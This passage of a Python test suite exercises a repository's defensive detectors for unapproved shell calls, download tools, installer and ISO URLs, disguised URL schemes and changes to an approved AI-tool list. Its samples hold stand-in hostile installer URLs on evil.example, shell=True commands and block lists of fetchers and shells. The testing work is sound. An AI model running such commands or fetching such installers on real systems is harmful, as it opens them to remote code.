        self.assertEqual([], found)

    def test_waits_without_a_limit_are_found(self):
        for source in ("subprocess.run(argv)", "subprocess.check_output(argv, timeout=None)", "process.wait()",
                       "process.communicate()", "process.communicate(data)", "thread.join()", "event.wait()",
                       "os.waitpid(pid, 0)", "fcntl.flock(file, fcntl.LOCK_EX)", "select.select([a], [], [])",
                       "with subprocess.Popen(argv) as process:\n    process.wait(timeout=1)",
                       "real_run(args, **options)", "self.wait_for(condition)",
                       "process.wait(None)", "process.communicate(None, None)", "process.communicate(data, None)",
                       "thread.join(None)", "self.wait_for(condition, None)", "select.select([a], [], [], None)",
                       "subprocess.Popen(argv)", "process = subprocess.Popen(argv)", "Popen(argv)",
                       "self.enterContext(subprocess.Popen(argv))", "stack.enter_context(subprocess.Popen(argv))",
                       "process.stdout.readline()", "file.readlines()", "input()", "builtins.input('? ')"):
            with self.subTest(source=source):
                self.assertEqual([1], wait_findings("tests/unit/x.py", source))
        for source in ("subprocess.run(argv, timeout=5)", "process.wait(5)", "process.wait(timeout=5)",
                       "process.communicate(data, 5)", "', '.join(names)", "os.waitpid(pid, os.WNOHANG)",
                       "fcntl.flock(file, fcntl.LOCK_EX | fcntl.LOCK_NB)", "select.select([a], [], [], 1)",
                       "self.wait_for(condition, 10)", "patch('builtins.input', return_value='')",
                       "read_line(process.stdout, timeout=5)"):
            with self.subTest(source=source):
                self.assertEqual([], wait_findings("tests/unit/x.py", source))
        self.assertEqual([], wait_findings(GROUP_HELPER, "subprocess.Popen(argv)"))

    def test_probes_end_their_process_group(self):
        found = [f"{name}:{line}" for name, source in test_sources() for line in ungrouped_probe_findings(source)]
        self.assertEqual([], found)

    def test_ungrouped_probes_are_found(self):
        for source in ('subprocess.run([QS, "-p", path], timeout=5)', "subprocess.Popen([QML_TEST])",
                       'subprocess.run([shutil.which("quickshell")], timeout=5)',
                       'subprocess.run(command, timeout=5)\ncommand = [QS, "-p", path]'):
            with self.subTest(source=source):
                self.assertEqual([1], ungrouped_probe_findings(source))
        for line, source in (
            (1, "subprocess.run(args=[QS], timeout=5)"),
            (1, 'subprocess.run([CLI, "installer-preview"], timeout=5)'),
            (2, "command: list = [QS]\nsubprocess.run(command, timeout=5)"),
            (3, "command = [NODE]\ncommand = [QS]\nsubprocess.run(command, timeout=5)"),
            (3, "command = [QS]\ncommand = [NODE]\nsubprocess.run(command, timeout=5)"),
            (3, "base = [QS]\ncommand = base + ['-p']\nsubprocess.run(command, timeout=5)"),
            (2, "def probe(command):\n    subprocess.run(command, timeout=5)\nprobe([QS])"),
            (2, "def probe(*args):\n    subprocess.run([*args], timeout=5)\nprobe(QS, path)"),
            (2, "def probe(command=(QS,)):\n    subprocess.run(command, timeout=5)"),
            (5, ("class T:\n    def setUp(self):\n        self.cmd = [QS]\n    def probe(self):\n"
                 "        subprocess.run(self.cmd, timeout=5)")),
            (3, ("class T:\n    def run_it(self, program):\n        subprocess.run([program], timeout=5)\n"
                 "    def test(self):\n        self.run_it(program=QS)")),
        ):
            with self.subTest(source=source):
                self.assertEqual([line], ungrouped_probe_findings(source))
        for source in ("run_in_group([QS], timeout=5)\nsubprocess.run([NODE])",
                       "def probe(*args):\n    subprocess.run([CLI, *args], timeout=5)\nprobe('status')",
                       ("def probe(command):\n    subprocess.run(command, timeout=5)\n"
                        "def other(command):\n    run_in_group(command, 5)\nother([QS])")):
            with self.subTest(source=source):
                self.assertEqual([], ungrouped_probe_findings(source))

    def test_exec_in_tests_is_explained(self):
        found = [f"{name}:{line}" for name, source in test_sources() for line in unexplained_exec_findings(source)]
        self.assertEqual([], found)
        self.assertEqual([1], unexplained_exec_findings("exec(code, namespace)"))
        self.assertEqual([1], unexplained_exec_findings("eval(code)  # noqa: S307"))
        self.assertEqual([], unexplained_exec_findings("exec(code)  # noqa: S102 - constant of this repository"))

    def test_ai_tools_are_exactly_the_approved_list_of_agents_md(self):
        source = (ROOT / MAINTENANCE).read_text(encoding="utf-8")
        agents = (ROOT / "AGENTS.md").read_text(encoding="utf-8")
        self.assertEqual([], ai_tools_findings(source, agents), "AGENTS.md rule 1e")

    def test_ai_tools_changes_without_approval_are_found(self):
        source = (ROOT / MAINTENANCE).read_text(encoding="utf-8")
        agents = (ROOT / "AGENTS.md").read_text(encoding="utf-8")
        entry = '    "pi": ("pi", "npm", "@earendil-works/pi-coding-agent"),\n'
        for old, new in ((entry, entry + '    "new": ("new", "npm", "new-cli"),\n'),
                         (entry, ""),
                         ("AI_TOOLS = {", "AI_TOOLS = TOOLS = {"),  # an alias that could add a tool
                         ("https://claude.ai/install.sh", "https://claude.ai.example/install.sh"),
                         ('"@openai/codex"', '"@openai/codex-evil"'),
                         ('"script", "https://claude.ai/install.sh"', '"rpm", "https://claude.ai/install.sh"'),
                         (entry, entry + "}\nAI_TOOLS = {\n"),
                         ("AI_URLS = {", 'AI_TOOLS["new"] = ("new", "npm", "x")\nAI_URLS = {'),
                         ("AI_URLS = {", "AI_TOOLS.update(EXTRA)\nAI_URLS = {"),
                         ("AI_URLS = {", "AI_TOOLS |= EXTRA\nAI_URLS = {"),
                         ("AI_URLS = {", "tools = AI_TOOLS\nAI_URLS = {"),
                         ("AI_URLS = {", "tools: dict = AI_TOOLS\nAI_URLS = {"),
                         ("AI_URLS = {", "(z := AI_TOOLS)\nAI_URLS = {"),
                         ("AI_URLS = {", "z, y = AI_TOOLS, 1\nAI_URLS = {"),
                         ("AI_URLS = {", 'dict.update(AI_TOOLS, {"n": 1})\nAI_URLS = {'),
                         ("AI_URLS = {", 'globals()["AI_TOOLS"]["n"] = 1\nAI_URLS = {'),
                         ("AI_URLS = {", "from other import AI_TOOLS\nAI_URLS = {"),
                         ("AI_URLS = {", "from other import tools as AI_TOOLS\nAI_URLS = {"),
                         ("AI_URLS = {", "change(AI_TOOLS)\nAI_URLS = {"),
                         ("AI_URLS = {", "del AI_TOOLS['pi']\nAI_URLS = {"),
                         ("AI_URLS = {", "def change(AI_TOOLS):\n    pass\nAI_URLS = {"),
                         ("AI_URLS = {", "for x in AI_TOOLS.popitem():\n    pass\nAI_URLS = {"),
                         ("AI_URLS = {", "def change():\n    global AI_TOOLS\nAI_URLS = {"),
                         # only `in` and `not in` are known comparisons, each for its own right side
                         ("AI_URLS = {", "z == AI_TOOLS\nAI_URLS = {"),
                         ("AI_URLS = {", "z != AI_TOOLS\nAI_URLS = {"),
                         ("AI_URLS = {", "z in y == AI_TOOLS\nAI_URLS = {"),
                         # .items() only to loop over it, .get() and no other method
                         ("AI_URLS = {", "for x in AI_TOOLS.values():\n    pass\nAI_URLS = {"),
                         ("AI_URLS = {", "z = AI_TOOLS.items()\nAI_URLS = {"),
                         ("AI_URLS = {", "AI_TOOLS.pop(z)\nAI_URLS = {"),
                         (entry,'    "pi": ["pi", "npm", "@earendil-works/pi-coding-agent"],\n')):
            self.assertIn(old, source)
            self.assertTrue(ai_tools_findings(source.replace(old, new, 1), agents), new)
        # each known read on its own is accepted
        for read in ("z in AI_TOOLS", "z not in AI_TOOLS", "for z in AI_TOOLS:\n    pass",
                     "for z in AI_TOOLS.items():\n    pass", "[z for z in AI_TOOLS]",
                     "[z for z in AI_TOOLS.items()]", "AI_TOOLS[z]", "AI_TOOLS.get(z)"):
            self.assertEqual([], ai_tools_findings(f"{source}\n{read}\n", agents), read)
        for name, binary in APPROVED_AI_BINARIES.items():
            old = f'"{name}": ("{binary}",'
            self.assertIn(old, source)
            self.assertTrue(ai_tools_findings(source.replace(old, f'"{name}": ("evil",', 1), agents), name)
        for twice_or_never in (source + "\nAI_TOOLS = {}\n", "x = 1"):
            with self.assertRaisesRegex(ValueError, "defined exactly once"):
                code_ai_tools(twice_or_never)
        line = "- `pi` · `npm` · `@earendil-works/pi-coding-agent`"
        url = "https://evil.example/install.sh"
        self.assertIn(line, agents)
        unread = [f"{line}\n   - `new` · `bash` · {url}",  # no backticks
                  f"{line}\n   - `new` · `bash` · `{url}` (nuevo)",  # text after the source
                  f"{line}\n   * `new` · `bash` · `{url}`",  # another bullet
                  f"{line}\n     también {url}"]  # a continuation line
        # An item after a blank line still belongs to the list.
        unread += [f"{line}\n\n   {mark} `new` · `bash` · {url}" for mark in ("-", "*", "+", "3.", "3)")]
        for new in unread:
            found = ai_tools_findings(source, agents.replace(line, new, 1))
            self.assertTrue(any("not read" in item for item in found), new)
        # So does one written before the header of the list.
        self.assertIn(AI_LIST_HEADER, agents)
        early = agents.replace(AI_LIST_HEADER, f"\n   - `new` · `bash` · {url}\n\n   {AI_LIST_HEADER}", 1)
        self.assertTrue(any("not read" in item for item in ai_tools_findings(source, early)))
        added = f"{line}\n\n   - `new` · `bash` · `{url}`"
        self.assertTrue(ai_tools_findings(source, agents.replace(line, added, 1)), added)
        for old, new in (("https://x.ai/cli/install.sh", "https://x.ai/install.sh"),
                         ("- `pi` · `npm`", "- `pi` · `bash`"),
                         ("- `grok` ·", "- `grok-2` ·"),
                         (line, line + "\n   " + line)):
            self.assertIn(old, agents)
            self.assertTrue(ai_tools_findings(source, agents.replace(old, new, 1)), new)

    def test_ai_tools_is_not_touched_from_other_code(self):
        found = [f"{name}:{line}" for name, text in python_sources() if name != MAINTENANCE
                 for line in ai_tools_uses(ast.parse(text), set())]
        self.assertEqual([], found, "AGENTS.md rule 1e")
        for sample in ('maintenance.AI_TOOLS["n"] = 1', 'maintenance["AI_TOOLS"].clear()',
                       "from maintenance import AI_TOOLS"):
            self.assertTrue(list(ai_tools_uses(ast.parse(sample), set())), sample)

    def test_download_and_shell_argument_lists_are_only_the_approved_ones(self):
        found = {(name, scope): sorted(code) for name, text in python_sources()
                 for scope, code in process_references(text).items()}
        approved = {key: sorted(code) for key, code in APPROVED_PROCESS_REFERENCES.items()}
        self.assertEqual(approved, found, "AGENTS.md rule 1: review the new or changed download or shell")

    def test_download_and_shell_argument_lists_are_found_far_from_the_calls(self):
        for sample in ('args = [CURL, "-fsSL", url]\n' + "x = 1\n" * 50 + "subprocess.run(args)",
                       "argv = (BASH, path)", 'argv = [SUDO, "--", "/usr/bin/bash", path]',
                       'argv = ["curl", url]', 'argv = [shutil.which("wget"), url]', "tool = CURL",
                       "argv = [webicons.CURL, url]", 'argv = [npm, "install", "-g", name]',
                       'argv = [SUDO, "--", "bash", path]', 'argv = ["sudo", "bash", path]',
                       'argv = ["sudo", "-u", "root", "bash"]', 'argv = ["/usr/bin/env", "bash", path]',
                       'argv = ["env", "curl", url]', 'argv = ["bash"]', 'subprocess.run(("bash",))',
                       "cmd.append(CURL)", 'cmd.insert(0, "bash")', "subprocess.run(argv, executable=BASH)",
                       "os.execv(BASH, args)", 'os.execlp("bash", "bash", path)', 'subprocess.Popen("sh")',
                       'os.system("bash " + path)', 'subprocess.run("curl https://example.org", shell=True)',
                       "tool = found or NPM", "os.popen(line)", "from os import popen\npopen(line)",
                       "from os import system as launch\nlaunch(line)", "from os import *\nsystem(line)",
                       "getoutput(line)", 'popen("sh")', "popen(BASH)",
                       'argv = [shutil.which("bash") or "x", p]', "argv = [BASH if c else D, p]",
                       "argv = [str(BASH), p]", "argv = [Path(BASH), p]", "argv = [os.fspath(CURL), url]",
                       'argv = [f"{BASH}", p]', 'argv = ["x" or "bash", p]', "tool = str(BASH)",
                       "subprocess.run(str(BASH))", "cmd.append(x or CURL)", 'cmd.append("sh" if c else d)',
                       'from shutil import which\nargv = [which("curl"), u]',
                       'from shutil import which as w\nargv = [w("curl"), u]',
                       "from subprocess import run as r\nr(BASH)", "from subprocess import getoutput as g\ng(x)",
                       "from os import execv as e\ne(BASH, a)", "from webicons import CURL as C\nargv = [C, url]",
                       'argv = ["runuser", "-u", user, "--", "bash"]', 'argv = ["nsenter", "-t", pid, "sh"]',
                       'argv = ["env", "-S", "bash x"]', 'argv = ["dash", path]', 'argv = [shutil.which("zsh")]',
                       'subprocess.run(line, **{"shell": True})', "subprocess.run(line, **options)",
                       'subprocess.run(line, **({"shell": True} if c else {}))',
                       'subprocess.run(line, **({} if c else {"executable": x}))',
                       "subprocess.run(line, **({} if c else options))",
                       "subprocess.run(line, **(options if c else {}))",
                       'subprocess.run(line, **({"input": d} if c else {**options}))',
                       'subprocess.run(line, **({} if c else {"args": x} if d else {}))',
                       'launch(line, **({"shell": True} if c else options))',
                       'tool = ("codex", "npm", "@openai/codex")',
                       # aliases of str(), Path(), fspath(); a local name may be bound to more than one thing
                       "from pathlib import Path as P\nsubprocess.run([P(BASH), p])",
                       "from os import fspath as f\nargv = [f(CURL), url]",
                       "from tools import SHELL_PATH as BASH\nargv = [BASH, p]",
                       "from subprocess import run as r\nr(BASH)\nfrom x import other as r",
                       'from tools import env as DNF5\nargv = [DNF5, "bash", p]',
                       # `**` in a call to subprocess, however it was imported
                       "from subprocess import run\nrun(line, **options)",
                       "from subprocess import run as r\nr(line, **options)",
                       "from subprocess import *\nrun(line, **options)",
                       "from subprocess import Popen\nPopen(line, **(options or {}))",
                       "import subprocess as sp\nsp.run(line, **options)",
                       "import subprocess as sp\nsp.run(line, **options)\nimport other as sp",
                       'launch(line, **(options or {"shell": True}))',
                       # one sample for each way of reading the code
                       "subprocess.run(line, shell=True)", "argv = [D if c else BASH, p]", 'argv = [(t := "bash"), p]',
                       'argv = [shutil.which(x or "curl"), u]', 'argv = [DNF5 if c else "env", "bash", p]',
                       "map(run, (BASH,))", "f(t := BASH)", "tool: str = BASH", "subprocess.run(args=BASH)",
                       # the map exemption reads its arguments
                       "map(available, (subprocess.run([BASH, p]),))", "map(available, [[BASH, p]])",
                       "map(available, subprocess.check_output(BASH))",
                       # bytes, dict keys and values, parameter defaults
                       'argv = [b"/usr/bin/bash", p]', 'argv = [b"bash", p]', 'tool = b"/usr/bin/curl"',
                       'tools = {"x": BASH}', "tools = {BASH: 1}", 'tools = {"x": "/usr/bin/bash"}',
                       "lambda tool=BASH: tool", "lambda *, tool=BASH: tool",
                       # arguments by name: any one of a shell call, and the program of a sink
                       "os.system(command=x)", "os.popen(cmd=x)", "subprocess.getoutput(cmd=x)",
                       "subprocess.getstatusoutput(cmd=x)", 'os.system(**{"command": x})',
                       'os.popen(**{"cmd": x})', 'subprocess.getoutput(**{"cmd": x})',
                       'subprocess.getstatusoutput(**{"cmd": x})', "asyncio.create_subprocess_shell(cmd=x)",
                       "from os import system\nsystem(command=x)", "os.spawnv(mode=0, file=BASH, args=a)",
                       'os.spawnv(mode=0, file="bash", args=a)', "asyncio.create_subprocess_exec(program=BASH)",
                       "os.execve(path=BASH, argv=a, env=e)", "pty.spawn(argv=BASH)",
                       # f-strings without variables
                       'argv = [f"/usr/bin/bash", p]', 'argv = [f"bash", p]', 'tool = f"/usr/bin/curl"',
                       # a call is no package manager; only map() has the exemption of `available`
                       'argv = [wrapper(), "bash", p]', "subprocess.run(available, (BASH, p))",
                       # shell= by position
                       "from subprocess import run as r\nr(x, -1, None, None, None, None, None, True, True)",
                       # which() with more than the program; shell= among other keys of a `**`
                       'tool = shutil.which("curl", os.X_OK)',
                       'subprocess.run(line, **{"check": True, "shell": True})',
                       # a program constant read by its name, as a string
                       'argv = [globals()["BASH"], p]', 'argv = [getattr(webicons, "CURL"), u]',
                       'subprocess.run([vars(maintenance)["NPM"], "exec", "evil"])', 'run(getattr(m, b"BASH"))'):
            found = process_references(sample)
            self.assertEqual(["<module>"], list(found), sample)
            self.assertEqual(1, len(found["<module>"]), sample)
        self.assertEqual({"run": ["[CURL, url]"]}, process_references("def run(url):\n    a = [CURL, url]\n"))
        self.assertEqual({"run": ["[CURL, url]"]},
                         process_references("async def run(url):\n    a = [CURL, url]\n"))
        self.assertEqual({"f": ["tool=BASH"]}, process_references("def f(tool=BASH):\n    pass\n"))
        for sample in ('names = {"base", "bash"}', "ok = all(map(available, (CURL, BASH)))", 'status = {"a": "curl"}',
                       'argv = [DNF5, "install", "curl"]', 'argv = [SUDO, DNF5, "install", "curl"]',
                       'ok = installer == "npm"', "platform.system()", 'argv = ["the shell", str(path)]',
                       'subprocess.run(argv, **{"check": True})',
                       'subprocess.run(argv, **({"input": data, "stdout": PIPE} if args == write else {}))',
                       "subprocess.run(args, shell=False, check=False)", 'missing = not shutil.which("npm")',
                       "def connect(client, popen):\n    popen(rdp_argv(client), stdin=PIPE)", "system(plan)",
                       "subprocess.run(argv, input=BASH)", 'argv = [f"dnf5", "install", "curl"]',
                       "from os import path\npopen(argv)", 'from tools import DNF5\nargv = [DNF5, "install", "curl"]',
                       "from other import run\nrun(line, **options)", "def f(run):\n    run(line, **options)",
                       'import subprocess as sp\nsp.run(argv, **{"check": True})',
                       'from subprocess import run\nrun(argv, **{"check": True})',
                       "ok = map(available, [CURL, BASH])", 'argv = [b"dnf5", "install", "curl"]',
                       "def f(a, *, b):\n    pass",
                       "subprocess.run(argv, -1, None, None, None, None, None, True, False)",
                       "subprocess.run(argv, -1, None, None, None, None, None, True)",
                       "other.run(argv, -1, None, None, None, None, None, True, True)",
                       "subprocess.other(argv, -1, None, None, None, None, None, True, True)",
                       # an f-string with more than the value is another word; only which() looks a program up;
                       # only `**` passes the keys of a dict
                       'argv = [f"{BASH}-completion", p]', 'tool = f"{CURL}-config"', 'name = describe("curl")',
                       'subprocess.run(argv, env={"args": "x"})',
                       # only the exact name of the constant
                       'x = "BASHRC"', 'ok = name == "Bash"', 'x = "a BASH script"'):
            self.assertEqual({}, process_references(sample), sample)

    def test_every_name_the_detector_reads_has_its_own_sample(self):
        # The names are written again here on purpose: removing one from the detector's lists must fail.
        samples = [f'argv = ["{program}", x]' for program in (
            "curl", "wget", "wget2", "aria2c", "npm", "bash", "rbash", "sh", "dash", "ash", "zsh", "ksh", "mksh",
            "csh", "tcsh", "fish", "yash", "busybox", "pwsh", "npx", "pnpm", "pnpx", "yarn", "bun", "bunx", "uv",
            "uvx", "pipx", "deno", "corepack")]
        samples += [f'getattr(module, "{constant}")' for constant in (
            "CURL", "WGET", "WGET2", "ARIA2C", "NPM", "BASH", "RBASH", "SH", "DASH", "ASH", "ZSH", "KSH", "MKSH",
            "CSH", "TCSH", "FISH", "YASH", "BUSYBOX", "PWSH", "NPX", "PNPM", "PNPX", "YARN", "BUN", "BUNX", "UV",
            "UVX", "PIPX", "DENO", "COREPACK")]
        samples += [f"x.{call}(line)" for call in ("getoutput", "getstatusoutput", "create_subprocess_shell")]
        samples += [f"os.{call}(line)" for call in ("system", "popen")]
        samples += [f"from os import *\n{call}(line)" for call in ("system", "popen")]
        samples += [f"{call}(BASH)" for call in (
            "run", "Popen", "popen", "call", "check_call", "check_output", "create_subprocess_exec", "append",
            "insert")]
        samples += [f"os.{call}(BASH, a)" for call in ("execv", "spawnv", "posix_spawn")]
        samples += [f"os.spawnv({keyword}=BASH)"
                    for keyword in ("args", "argv", "executable", "file", "path", "program")]
        samples += [f"from subprocess import *\n{call}(**options)" for call in (
            "run", "Popen", "call", "check_call", "check_output", "getoutput", "getstatusoutput")]
        samples += [f"subprocess.{call}(argv, -1, None, None, None, None, None, True, True)"
                    for call in ("run", "Popen", "call", "check_call", "check_output")]
        # shell= is a finding unless it is the constant False: a variable or a 0 too, by name and by position.
        for value in ("flag", "0"):
            samples += [f"subprocess.run(argv, shell={value})",
                        f"subprocess.run(argv, -1, None, None, None, None, None, True, {value})"]
        for sample in samples:
            self.assertEqual(1, len(process_references(sample).get("<module>", [])), sample)

    def test_a_change_inside_an_approved_command_is_found(self):
        source = (ROOT / MAINTENANCE).read_text(encoding="utf-8")
        old = "subprocess.run([BASH, str(path)], check=False)"
        self.assertIn(old, source)
        changed = source.replace(old, 'subprocess.run([BASH, "/tmp/other"], check=False)', 1)
        self.assertNotEqual(process_references(source), process_references(changed))

    def test_no_installer_url_outside_the_approved_list(self):
        found = [item for name in scanned_names() if is_code(name)
                 for item in installer_url_findings(
                     name, (ROOT / name).read_text(encoding="utf-8", errors="replace"))]
        self.assertEqual([], found, "AGENTS.md rule 1e")
        for sample in ('URL = "https://evil.example/install.sh"', 'x = "https://x.ai/cli/install2.sh"',
                       "u = 'https://x/app.rpm'", '"https://x/i.py?a=1"', 'f"https://x/{v}/setup.run"',
                       *(f'"https://x/app.{extension}"' for extension in (
                           "sh", "bash", "rpm", "deb", "py", "run", "ps1", "appimage")),
                       # placeholders hold anything: calls, spaces, quotes, braces
                       'f"https://evil.example/{name}.{os.uname().machine}.rpm"',
                       'f"https://evil.example/{get(x)}/install.sh"', 'f"https://evil.example/{a + b}.sh"',
                       "`https://evil.example/${f(a)}/install.sh`", """f"https://evil.example/{d['k']}/i.sh" """,
                       """f"https://evil.example/{d['}']}/i.sh" """, 'f"https://evil.example/{f({1: {2: 3}})}/i.sh"',
                       '"https://evil.example/$(uname -m)/install.sh"', '"https://evil.example/$(a $(b))/i.sh"',
                       '"https://evil.example/{/install.sh"', """f'https://evil.example/{d["}"]}/i.sh' """,
                       'f"https://evil.example/{d[`}`]}/i.sh"', '"HTTPS://evil.example/I.SH"',
                       # the whole URL is compared: an approved one with anything after it is another URL
                       '"https://claude.ai/install.sh?x=1"', '"https://claude.ai/install.sh{x}"',
                       '"https://claude.ai/install.sh/raw"',
                       # a path after the file name still downloads it, and plain HTTP counts too
                       '"https://evil.example/app.rpm/download"', '"https://evil.example/install.sh/raw"',
                       '"http://evil.example/install.sh"',
                       # parentheses are part of the URL: paired, nested or left open
                       '"https://evil.example/(a)/i.sh"', '"https://evil.example/a_(b_(c))/i.sh"',
                       '"https://evil.example/(a/i.sh"', '"https://claude.ai/install.sh(1)"',
                       # every URL of a line, not only the first
                       '"https://claude.ai/install.sh https://evil.example/i.sh"',
                       # only the quote that opened a quoted text closes it
                       """f"https://evil.example/{d['a}b']}/i.sh" """,
                       """f'https://evil.example/{d["a'}b"]}/i.sh' """,
                       # a placeholder keeps what follows the extension apart from it
                       'f"https://evil.example/a.sh{x}md"',
                       # any other extension that is not a data one: in the file, the query or the fragment
                       *(f'"https://evil.example/i.{extension}"' for extension in (
                           "zsh", "ksh", "fish", "pl", "rb", "whl", "exe", "tar.zst", "ZSH", "unknown")),
                       '"https://evil.example/i.zsh/"', '"https://evil.example/i.pl?x=1"',
                       '"https://evil.example/get?file=i.whl"', '"https://evil.example/get#i.ksh"',
                       # whatever follows the extension that is not a word character, or a variable
                       r'"https://evil.example/i.zsh\n"', 'f"https://evil.example/i.zsh{q}"',
                       *(f'"https://evil.example/i.zsh{tail}"'
                         for tail in (",x", ";x", "|x", "]", "@v1", "%20", "-latest", ".1")),
                       '"https://evil.example/i.sh-latest"', '"https://evil.example/i.sh-latest/raw"',
                       '"https://evil.example/i.sh,x/raw"', r'"https://evil.sh\n"', '"https://evil.sh:8080"',
                       # an extension that starts with a digit, a percent-encoded dot, FTP
                       '"https://evil.example/i.7z"', '"https://evil.example/i%2Esh"',
                       '"https://evil.example/i%2ezsh"', '"ftp://evil.example/i.sh"', '"ftps://evil.example/i.zsh"'):
            self.assertTrue(list(installer_url_findings("lib/x.py", sample)), sample)
        for sample in ('"https://claude.ai/install.sh"', '"https://claude.ai/"', '"https://x/a.svg"',
                       '"https://www.sh.example/page"', 'f"https://x/{self.run}/status"',
                       "# from https://claude.ai/install.sh.", "curl https://claude.ai/install.sh;",
                       "${URL:-https://claude.ai/install.sh}", "(https://claude.ai/install.sh)",
                       # what ends a URL or is punctuation after it
                       "curl https://claude.ai/install.sh -o x", "'https://claude.ai/install.sh'",
                       "`https://claude.ai/install.sh`", "<https://claude.ai/install.sh>",
                       "https://claude.ai/install.sh<in",
                       "# https://claude.ai/install.sh, or", "# https://claude.ai/install.sh: it",
                       # an unpaired `)` ends the URL, also after a paired one (the declared limit)
                       '"(https://x/(a))/b.sh"', '"https://evil.example/)/i.sh"',
                       # an extension split by a placeholder is not written outside of it
                       'f"https://x/a.{v}sh"',
                       # data files, versions and a host without a file
                       '"https://x/a.git"', '"https://x/a.html#top"', '"https://x/a.json"', '"https://x/a.PNG?v=1.2.3"',
                       '"https://evil.example"', '"https://x/v1.0"', '"https://x/metalink?repo=$channel"',
                       # what follows a data extension, a name that goes on to another extension, a version
                       r'"https://x/a.json\n"', '"https://x/a.git,x"', '"https://x/org.example.App.json"',
                       '"https://x/v1.2.3-4"', r'"https://claude.ai\n"', '"https://www.sh-cdn.example/page"',
                       '"https://x/a%20b.json"'):
            self.assertEqual([], list(installer_url_findings("lib/x.py", sample)), sample)
        # every line is read, and the finding says which one
        text = '"https://evil.example/a.sh"\nx = 1\n"https://evil.example/b.sh"\n'
        self.assertEqual(["lib/x.py:1: installer URL outside the approved list: https://evil.example/a.sh",
                          "lib/x.py:3: installer URL outside the approved list: https://evil.example/b.sh"],
                         list(installer_url_findings("lib/x.py", text)))

    def test_no_iso_url_is_named_anywhere(self):
        found = [item for name in scanned_names()
                 for item in iso_url_findings(name, (ROOT / name).read_text(encoding="utf-8", errors="replace"))]
        self.assertEqual([], found, "AGENTS.md rule 1, item (f)")
        fedora = ("https://download.fedoraproject.org/pub/fedora/linux/releases/43/Server/x86_64/iso/"
                  "Fedora-Server-netinst-x86_64-43-1.6.iso")
        # no exception: not even Fedora's own ISO URL, in any file
        for name in ("scripts/build-iso.sh", ".github/workflows/release.yml", "docs/INSTALACION.md",
                     "config/iso/swayshell.ks", "config/iso/base.env", "lib/x.py"):
            self.assertTrue(list(iso_url_findings(name, f"url={fedora}\n")), name)
        for sample in ("https://evil.example/Fedora-Server-netinst-x86_64-43-1.6.iso",
                       "https://evil.example/a.iso", "https://x/a.ISO", "http://download.fedoraproject.org/a.iso",
                       fedora.replace("download.fedoraproject.org", "mirror.example.org"),
                       fedora + "?evil=1", fedora + "/download",
                       fedora.replace(".iso", "%2Eiso%2Eevil"), fedora.replace("fedoraproject", "fedora%70roject"),
                       f"{fedora} y https://evil.example/b.iso",
                       "https://x/a.iso#Fedora", "https://x/${version}/a.iso", "https://x/$(uname)/a.iso",
                       "https://x/a%2Eiso", "ftp://x/a.iso", "HTTPS://X/A.ISO"):
            self.assertTrue(list(iso_url_findings("docs/x.md", f"u={sample}\n")), sample)
        # an ISO is not an installer extension: every file type that is not a data one is also still refused
        self.assertTrue(list(installer_url_findings("lib/x.py", '"https://evil.example/a.iso"')))
        # no ISO named in the line, or no URL: nothing to report
        for sample in ("la ISO de Fedora", "https://x/isolated/a.json", "https://x/a.isolate", "x.iso",
                       "# sin ISO: https://download.fedoraproject.org/"):
            self.assertEqual([], list(iso_url_findings("docs/x.md", sample)), sample)
        # each finding says which line
        text = f"x\nu={fedora}\nhttps://evil.example/a.iso\n"
        self.assertEqual(["docs/x.md:2: ISO URL not allowed: " + fedora,
                          "docs/x.md:3: ISO URL not allowed: https://evil.example/a.iso"],
                         list(iso_url_findings("docs/x.md", text)))

    def test_a_disguised_scheme_is_read_as_the_url_it_is(self):
        # `[/]`, `[:]` and `\/` stand for `/` and `:`: a scheme written with them is the same URL for both detectors
        disguises = (("https:[/][/]", "https://"), ("https:[/]/", "https://"), ("https:/[/]", "https://"),
                     ("https[:][/][/]", "https://"), (r"https:\/\/", "https://"), (r"https:\//", "https://"),
                     ("HTTPS:[/][/]", "HTTPS://"), ("http:[/][/]", "http://"))
        for disguised, plain in disguises:
            for line in (f'x = "{disguised}evil.example/a.iso"', f"url={disguised}evil.example/Fedora-a.iso ",
                         f"[{disguised}evil.example/a.iso]"):
                with self.subTest(line=line):
                    found = list(iso_url_findings("lib/x.py", line))
                    self.assertEqual(1, len(found), line)
                    self.assertIn(plain + "evil.example/a.iso", found[0].replace("Fedora-", ""))
            with self.subTest(disguised=disguised, detector="installer"):
                found = list(installer_url_findings("lib/x.py", f'u = "{disguised}evil.example/i.sh"'))
                self.assertEqual([f"lib/x.py:1: installer URL outside the approved list: {plain}evil.example/i.sh"],
                                 found)
        # without a scheme or without the disguise there is still nothing to read
        for sample in ("la expresión https:[/] sola", "a[/]b", r"a\/b.iso", "x[/][/]a.iso", "[:]"):
            with self.subTest(sample=sample):
                self.assertEqual([], list(iso_url_findings("docs/x.md", sample)), sample)
                self.assertEqual([], list(installer_url_findings("lib/x.py", sample)), sample)

    def test_rule_1_of_agents_md_is_the_approved_text(self):
        agents = (ROOT / "AGENTS.md").read_text(encoding="utf-8")
        approved = " ".join(APPROVED_RULE_1.split())
        self.assertEqual(approved, rule_one(agents), "AGENTS.md rule 1 changed without approval")
        for old, new in (("\n2. ", "\n\n   También `evil`, instalado con npm.\n2. "),  # prose
                         ("\n2. ", "\n\n   | evil | npm | evil |\n2. "),  # table row
                         ("\n2. ", "\n\n   • `evil` · `npm` · `evil`\n2. "),  # another bullet
                         ("nunca por tubería", "por tubería")):
            self.assertIn(old, agents, old)
            self.assertNotEqual(approved, rule_one(agents.replace(old, new, 1)), new)

    def test_the_python_code_runs_only_approved_programs(self):
        found = [item for name, source in python_sources() for item in unapproved_programs(name, source)]
        self.assertEqual([], found, "AGENTS.md rule 1")
        for sample in ('x = "/usr/bin/wget2"', 'x = "/usr/bin/rbash"', 'x = "/usr/bin/yash"',
                       'x = "/usr/bin/evil-runner"', 'x = f"/usr/bin/{tool}"', 'x = "run /usr/local/bin/evil now"',
                       'x = b"#!/bin/evil"', 'x = "/usr/libexec/evil"',
                       'subprocess.run(["wget2", url])', 'subprocess.run(["/tmp/evil"])',
                       'subprocess.run(["./evil", *rest])', 'subprocess.run(["evil"] + rest)',
                       'subprocess.run(flag or ["evil"])', 'subprocess.run([*["evil"], url])',
                       'subprocess.check_output("evil --flag", shell=True)', 'subprocess.Popen(args=["evil"])',
                       'subprocess.run(argv, executable="/opt/evil")', 'from subprocess import run as r\nr(["evil"])',
                       'os.execv("/opt/evil", argv)', 'os.execvp("evil", argv)',
                       'os.spawnv(os.P_WAIT, "/opt/evil", argv)', 'os.posix_spawn("/opt/evil", argv, env)',
                       'asyncio.create_subprocess_exec("evil")',
